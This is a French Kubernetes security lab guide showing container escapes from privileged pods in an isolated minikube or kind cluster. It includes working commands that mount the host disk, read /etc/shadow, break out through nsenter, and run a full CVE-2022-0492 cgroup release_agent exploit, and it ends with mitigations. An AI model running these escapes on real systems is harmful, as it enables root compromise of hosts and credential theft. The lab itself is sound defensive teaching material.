# Lab 01 — Sans Sandbox : Comprendre la Surface d'Attaque

> **Durée** : 20-30 min  
> **Objectif** : Démontrer concrètement ce qu'un container non isolé peut faire sur l'hôte  
> **Pré-requis** : minikube ou kind, kubectl

---

## ⚠️ Contexte

Ce lab montre des **techniques d'exploitation réelles**. Toutes les manipulations se font dans un environnement de lab **isolé**. Ne jamais reproduire en production.

---

## Setup de l'environnement

### Option A — minikube (recommandé)
```bash
# Lancer minikube
minikube start --driver=docker --kubernetes-version=v1.29.0

# Vérifier
kubectl get nodes
```

### Option B — kind
```bash
cat <<EOF | kind create cluster --config=-
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
name: sandbox-lab
nodes:
- role: control-plane
- role: worker
EOF
```

---

## Étape 1 — Container normal (non-root)

Déployer un container "sain" :

```bash
kubectl apply -f manifests/01-safe-pod.yaml
```

```bash
# Entrer dans le container
kubectl exec -it safe-pod -- sh

# Observer les limitations
whoami        # → nobody ou uid 1000
id            # → uid=1000 gid=1000
ps aux        # → seulement les processus du container
cat /proc/1/cgroup  # → cgroups isolés
hostname      # → nom du pod, pas de l'hôte
exit
```

**Résultat attendu** : Le container est bien isolé, aucun accès à l'hôte.

---

## Étape 2 — Container root sans restrictions

```bash
kubectl apply -f manifests/02-root-pod.yaml
kubectl exec -it root-pod -- sh

whoami        # → root !
id            # → uid=0 gid=0
```

Mais on reste dans le namespace du container... pour l'instant.

---

## Étape 3 — Container privilegié : l'escalade

```bash
kubectl apply -f manifests/03-privileged-pod.yaml
kubectl exec -it privileged-pod -- sh
```

### 3.1 Accéder aux devices de l'hôte
```bash
# Lister les disques de l'HÔTE (pas du container !)
ls /dev/sd* /dev/vd* 2>/dev/null || ls /dev/

# Sur minikube, on voit le disque du node
fdisk -l 2>/dev/null | head -20
```

### 3.2 Monter le filesystem de l'hôte
```bash
# Monter le disque root de l'hôte dans /mnt/host
# ⚠️ Ceci donne accès à TOUT le système de fichiers hôte
mkdir /mnt/host
mount /dev/sda1 /mnt/host 2>/dev/null || \
  mount /dev/vda1 /mnt/host 2>/dev/null || \
  echo "Adapter le device selon votre environnement"

# Lire des fichiers sensibles de l'HÔTE
cat /mnt/host/etc/shadow 2>/dev/null
ls /mnt/host/root/ 2>/dev/null
```

### 3.3 Escape via /proc de l'hôte
```bash
# Accéder aux namespaces de l'hôte via /proc/1
ls /proc/1/ns/
# → on voit les namespaces du processus init de l'HÔTE

# Lire l'environnement du processus 1 de l'hôte
cat /proc/1/environ | tr '\0' '\n' | head -20
```

### 3.4 Lancer un processus dans le namespace hôte (nsenter)
```bash
# nsenter permet d'entrer dans les namespaces du PID 1 (hôte)
nsenter --target 1 --mount --uts --ipc --net --pid -- \
  /bin/bash -c "hostname && whoami && cat /etc/shadow | head -3"
# → on est maintenant ROOT sur l'HÔTE 🚨
```

```bash
exit  # Sortir du pod
```

---

## Étape 4 — CVE-2022-0492 (cgroup escape) — Simulation

Cette CVE exploite `release_agent` dans les cgroups v1 :

```bash
kubectl apply -f manifests/04-cgroup-escape-demo.yaml
kubectl exec -it cgroup-escape-demo -- bash
```

```bash
# Vérifier si cgroup v1 est disponible
cat /proc/1/cgroup

# Créer un cgroup temporaire
mkdir /tmp/cgrp && mount -t cgroup -o memory cgroup /tmp/cgrp

# Activer notify_on_release
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release

# Trouver le chemin du container sur l'hôte
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab | head -1)
echo "Host overlay path: $host_path"

# Écrire un payload dans release_agent
echo "$host_path/cmd" > /tmp/cgrp/release_agent

# Créer le script à exécuter SUR L'HÔTE
cat > /cmd <<EOF
#!/bin/sh
id > /output
hostname >> /output
cat /etc/shadow >> /output 2>/dev/null
EOF
chmod +x /cmd

# Déclencher l'exécution
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
sleep 1

# Résultat : code exécuté en ROOT sur l'HÔTE
cat /output
```

---

## Résumé des vulnérabilités démontrées

| Vecteur | Impact | Mitigation |
|---|---|---|
| Container privilegié | Root sur l'hôte complet | Interdire `privileged: true` |
| Mount de /dev | Accès disques hôte | Seccomp `mount` bloqué |
| nsenter via /proc/1 | Escape namespace complet | Masquer /proc hôte |
| cgroup release_agent | Exec root hôte | Seccomp + AppArmor |

---

## Nettoyage

```bash
kubectl delete -f manifests/
```

---

## Ce que vous allez corriger dans les labs suivants

- **Lab 02** : Seccomp bloque `mount`, `ptrace`, `nsenter`
- **Lab 03** : AppArmor restreint les chemins montables
- **Lab 04** : gVisor intercepte TOUS les syscalls dans un kernel virtuel
- **Lab 05** : Kata isole dans une VM dédiée

---

## ✅ Test de validation

```bash
./test.sh
```
